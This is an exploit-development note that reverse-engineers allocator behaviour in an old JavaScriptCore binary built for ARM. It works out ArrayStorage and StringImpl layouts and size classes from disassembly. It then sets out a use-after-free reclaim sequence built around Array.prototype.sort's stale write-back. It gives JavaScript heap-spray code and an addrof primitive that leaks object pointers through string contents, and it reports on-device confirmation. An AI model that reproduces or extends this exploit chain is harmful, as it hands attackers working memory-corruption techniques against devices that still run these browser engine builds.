# String object allocation and JSArray storage size classes (342 / 1098 JSC)

Date: 2026-12-20 (offline static review, consolidated)
Input: `sfi_extract/anon_sec3_elf` (ELF32 ARM, 8,074,044 B, stripped).
Sections: RO vaddr `0x630000` file `0x34` size `0x79fadc`;
RW vaddr `0xdd0000` file `0x7a0034` size `0xe82c`.

---

## Q1 — ArrayStorage allocation for a 64-element dense array

### Layout (confirmed from disassembly + sort analysis)

```
ArrayStorage (fastMalloc'd block):
  +0x00  m_length              (u32)
  +0x04  m_numValuesInVector   (u32)
  +0x08  m_sparseValueMap      (ptr, NULL = dense)
  +0x0c  m_subclassData        (u32)
  +0x10  m_allocBase            (ptr, stored by increaseVectorLength)
  +0x14  (padding/reserved)    (u32)
  +0x18  m_vector[0].payload   (u32)
  +0x1c  m_vector[0].tag       (u32)
  ...8 bytes per JSValue element...
```

Header = 0x18 = 24 bytes.  Per-element = 8 bytes.
**Allocation request = `0x18 + m_vectorLength × 8`** (indexBias = 0 for new arrays).

JSArray GC object fields:
- `+0x2c` m_vectorLength
- `+0x30` indexBias (typically 0)
- `+0x34` m_storage (pointer to ArrayStorage at allocBase + indexBias×8)

### increaseVectorLength (VA 0x6856d8) — growth policy

```
Input: (JSArray* this, unsigned desired)   // desired = index + 1

if old_vectorLength == 0:
    newVecLen = max(desired, *global_hint_at_0xdd0184)
else:
    newVecLen = desired + floor(desired / 2) + (desired & 1)
             = ceil(desired × 3/2)                   // 1.5× growth

newVecLen = min(newVecLen, 0x1FFFFFFC)              // hard cap

Allocation: tryFastRealloc(allocBase, 0x18 + newVecLen × 8)  // VA 0x6395f4
```

The global hint at `0xdd0184` starts at 0 (from the ELF image) and is updated to
`min(newVecLen, 4)` on each call.  After a few arrays exist (normal after page
load) it reaches 4 and stays there.

Key disassembly:
```
0x68577a  mov.w  r8, #0x18           ; header size
0x68577e  add    r0, r6              ; r0 = indexBias + newVecLen
0x685782  add.w  r2, r8, r0, lsl #3  ; alloc_size = 0x18 + (bias + newVecLen) * 8
0x685788  bl     #0x6395f4           ; tryFastRealloc
```

### Growth trace for `var a=[]; for(var i=0;i<64;i++) a[i]=obj;`

**Realistic case** (global_hint = 4, steady state after any page load):

| Growth | index | desired | old VL | new VL | Alloc request (bytes) |
|--------|-------|---------|--------|--------|-----------------------|
| 1      | 0     | 1       | 0      | 4      | 56   (0x38)           |
| 2      | 4     | 5       | 4      | 8      | 88   (0x58)           |
| 3      | 8     | 9       | 8      | 14     | 136  (0x88)           |
| 4      | 14    | 15      | 14     | 23     | 208  (0xD0)           |
| 5      | 23    | 24      | 23     | 36     | 312  (0x138)          |
| 6      | 36    | 37      | 36     | 56     | 472  (0x1D8)          |
| 7      | 56    | 57      | 56     | 86     | **712  (0x2C8)**      |

**Result: m_vectorLength = 86, allocation = 712 bytes.**

Cold-start case (global_hint = 0, first array in a fresh runtime):

| Growth | index | desired | old VL | new VL | Alloc (bytes) |
|--------|-------|---------|--------|--------|---------------|
| 1      | 0     | 1       | 0      | 1      | 32  (0x20)    |
| 2      | 1     | 2       | 1      | 3      | 48  (0x30)    |
| 3      | 3     | 4       | 3      | 6      | 72  (0x48)    |
| 4      | 6     | 7       | 6      | 11     | 112 (0x70)    |
| 5      | 11    | 12      | 11     | 18     | 168 (0xA8)    |
| 6      | 18    | 19      | 18     | 29     | 256 (0x100)   |
| 7      | 29    | 30      | 29     | 45     | 384 (0x180)   |
| 8      | 45    | 46      | 45     | 69     | **576 (0x240)**|

**Result: m_vectorLength = 69, allocation = 576 bytes.**

Sort write-back region (for 64 sorted elements): offsets 0x18–0x217 = 512 bytes.

---

## Q2 — StringImpl allocation paths

### StringImpl layout (from createUninitialized at VA 0x63be1e)

```
StringImpl (single fastMalloc'd block, inline 16-bit data):
  +0x00  m_refcount_and_flags  (u32, initial 0x88 = refcount 1 + flags 0x08)
  +0x04  m_length              (u32)
  +0x08  m_data                (ptr, points to this + 0x14 for inline data)
  +0x0c  m_hashAndFlags        (u32, initially 0)
  +0x10  (reserved)            (u32, initially 0)
  +0x14  inline UChar data[0]  ← 16-bit character data begins here
```

**Header = 0x14 = 20 bytes.**
**Allocation request = `0x14 + L × 2` = `20 + 2L`** (for a string of length L).

This build creates **only 16-bit (UChar) inline strings** from the
createUninitialized function.  No separate 8-bit (Latin-1) StringImpl path
exists; the 8-bit string optimization was not backported to this March 2012
WebKit build.

Key disassembly (0x63be5e):
```
0x63be5e  movs   r0, #0x14          ; header size = 20
0x63be60  add.w  r0, r0, r4, lsl #1 ; alloc = 0x14 + length * 2
0x63be64  bl     #0x639504          ; fastMalloc(alloc)
0x63be68  add.w  r1, r0, #0x14     ; data_ptr = alloc_base + 0x14
0x63be78  str    r1, [r0, #8]      ; m_data = data_ptr (inline)
```

### Separate-buffer path (toLowerCase, toUpperCase)

`toLowerCase` (VA 0x6a4ec6) allocates character data **separately**:

```
0x6a4f6e  lsls   r0, r5, #1        ; alloc = length * 2 (buffer only)
0x6a4f70  bl     #0x639504          ; fastMalloc(length * 2)
```

This produces TWO allocations (a header + a buffer), not one inline block.
Not suitable for size-class matching.

### Which methods create inline flat strings

| Method | Single alloc? | Formula | Notes |
|--------|---------------|---------|-------|
| `String.fromCharCode(…)` | Yes | `0x14 + nArgs × 2` | Via createUninitialized |
| `Array.prototype.join("")` | Yes | `0x14 + totalLen × 2` | Via StringBuilder → createUninitialized |
| `toLowerCase`/`toUpperCase` | **No** | `L × 2` buffer + header | Two allocations |
| `substring`/`slice` (short) | Depends | May copy → `0x14 + subLen × 2` | Long strings may share |
| String concatenation (`+`) | No (rope) | Rope header only | Flattens later |

For exploit purposes: **`Array.prototype.join` and `String.fromCharCode`** are
the reliable paths to produce a single inline StringImpl allocation of controlled
size.

### Empirical confirmation (from on-device test, L=726)

Previous testing confirmed: `join("")` on an array of 726 NUL chars reclaimed a
freed 1464-byte ArrayStorage block.  With the 20-byte header formula:
`0x14 + 726×2 = 1472`.  The 8-byte difference (1464 vs 1472) means the system
allocator rounds up to 16-byte boundaries at this size range, placing both
requests in the same allocation bucket.  The hash/flags field at `+0x0C` being
zero (hash not yet computed) is what makes the reclaim safe for the dense-path
stale write (see below).

### Critical: m_sparseValueMap overlay

When a StringImpl reclaims a freed ArrayStorage block:

| Block offset | ArrayStorage reads as | StringImpl has |
|---|---|---|
| +0x00 | m_length | refcount/flags (0x88+) |
| +0x04 | m_numValuesInVector | m_length (L) |
| +0x08 | **m_sparseValueMap** | **m_data ptr (NON-NULL)** |
| +0x0c | subclassData | m_hashAndFlags (0) |

The sort checks `[r5+8]` for NULL to decide dense vs sparse path
(0x6867e4: `ldr sl, [r5, #8]`).  A StringImpl at +0x08 has its non-null `m_data`
pointer, so the sort takes the **sparse branch** (reloads m_storage from the live
JSArray — safe, no stale write).

**Therefore**: direct StringImpl reclaim blocks the dense-path stale write-back.
The correct exploit sequence (confirmed by `sort_reclaim_test.html`) is:

1. **Reclaim with another ArrayStorage** of the same size (m_sparseValueMap = NULL
   → dense path → stale write-back succeeds, corrupting victim array elements).
2. Use StringImpl spray as the **secondary** step (addrof, fakeobj) where the
   sort's written JSValues overlap with string character data.

---

## Q3 — Size-class matching

### Formula

| Freed ArrayStorage | fastMalloc request | Matching StringImpl L | StringImpl request |
|---|---|---|---|
| vecLen=86 (realistic) | 712 | **L = 346** | 712 |
| vecLen=69 (cold start) | 576 | **L = 278** | 576 |

General: `L = (ArrayStorageAllocSize − 20) / 2`

The system allocator (at VA 0x5016, below the JSC image) likely uses 8- or
16-byte size classes at these sizes.  Empirical evidence (L=726 for 1464-byte
ArrayStorage) shows **16-byte bucketing** in that size range, so a ±8 byte
mismatch is tolerable.  To be safe, target **exact byte match**.

### Construction sequence (JavaScript)

```javascript
// === For the realistic case (vecLen=86, 712-byte target) ===
var L = 346;

// Method 1: Array.join — single flat StringImpl allocation
var spray = Array(L + 1).join("\u0000");

// Method 2: fromCharCode — single flat allocation
var codes = [];
for (var i = 0; i < L; i++) codes[i] = 0;
var spray = String.fromCharCode.apply(null, codes);
```

### Controlled bytes for addrof

When a StringImpl of length L reclaims the freed ArrayStorage, the sort's
write-back writes JSValues starting at block offset 0x18 = character byte
offset 0x18 − 0x14 = 4.

```
Char byte offset    Block offset    Sort writes element #
0–3                 0x14–0x17       (header gap, not written by sort)
4–11                0x18–0x1F       element 0 (payload + tag)
12–19               0x20–0x27       element 1
20–27               0x28–0x2F       element 2
...
```

For addrof: place a target object at sort index 0.  After the stale write-back,
read the string's chars 2–5 (char bytes 4–11) to extract the JSValue (the
object's pointer in the payload word at char bytes 4–7).

**Initial string content** — zeros at char byte offsets 4–11 (chars 2–5) so the
overwrite is detectable:

```javascript
function makeAddrOfStr(L) {
    var a = [];
    a[0] = 0x4141;   // chars 0-1: filler (block +0x14-0x17)
    a[1] = 0x4141;
    a[2] = 0;         // chars 2-5: target for overwrite (block +0x18-0x1F)
    a[3] = 0;
    a[4] = 0;
    a[5] = 0;
    for (var i = 6; i < L; i++) a[i] = 0x4242;  // rest: filler
    return String.fromCharCode.apply(null, a);
}
```

After sort writes the leaked JSValue into the string:
```javascript
var lo = spray.charCodeAt(2) | (spray.charCodeAt(3) << 16);  // payload (object ptr)
var hi = spray.charCodeAt(4) | (spray.charCodeAt(5) << 16);  // tag (-2 = cell)
```

---

## Q4 — 342 / 1098 comparison

All allocation helper functions are **byte-identical** between 342 and 1098:

| Function | VA | Bytes compared | Result |
|---|---|---|---|
| `increaseVectorLength` | `0x6856d8` | 288 | IDENTICAL |
| `tryFastRealloc` | `0x6395f4` | 16 | IDENTICAL |
| `fastMalloc` | `0x639504` | 32 | IDENTICAL |
| `StringImpl::createUninitialized` | `0x63be1e` | 96 | IDENTICAL |
| putByIndex fast path | `0x686aae` | 144 | IDENTICAL |

The 1098 JSC ELF (SFI offset `0x36c4634`, build date Oct 21 2013) has the same
ArrayStorage layout, the same StringImpl layout, the same 1.5× growth policy,
and identical allocation sizes.  Neither build has 8-bit StringImpl.  All
size-class calculations apply to both builds.

---

## Key VAs

| VA (Thumb) | File offset | Role |
|---|---|---|
| `0x63be1e` | `0x9e52` | `StringImpl::createUninitialized` — alloc `0x14 + L×2` |
| `0x63be80` | `0x9eb4` | `StringImpl::create(UChar*, len)` — createUninitialized + memcpy |
| `0x63bede` | `0x9f12` | `StringImpl::create(LChar*, len)` — creates 16-bit copy of 8-bit input |
| `0x639504` | `0x9538` | `fastMalloc(size)` → system allocator at VA `0x5016` |
| `0x6395f4` | `0x9628` | `tryFastRealloc(old, new_size)` → system realloc at VA `0x504a` |
| `0x6856d8` | `0x4970c` | `increaseVectorLength(JSArray*, desired)` |
| `0x686aae` | `0x4aae2` | putByIndex fast path (push-style append at m_length) |
| `0x6857f4` | `0x49828` | `putSlowCase` (generic indexed put, calls increaseVectorLength) |
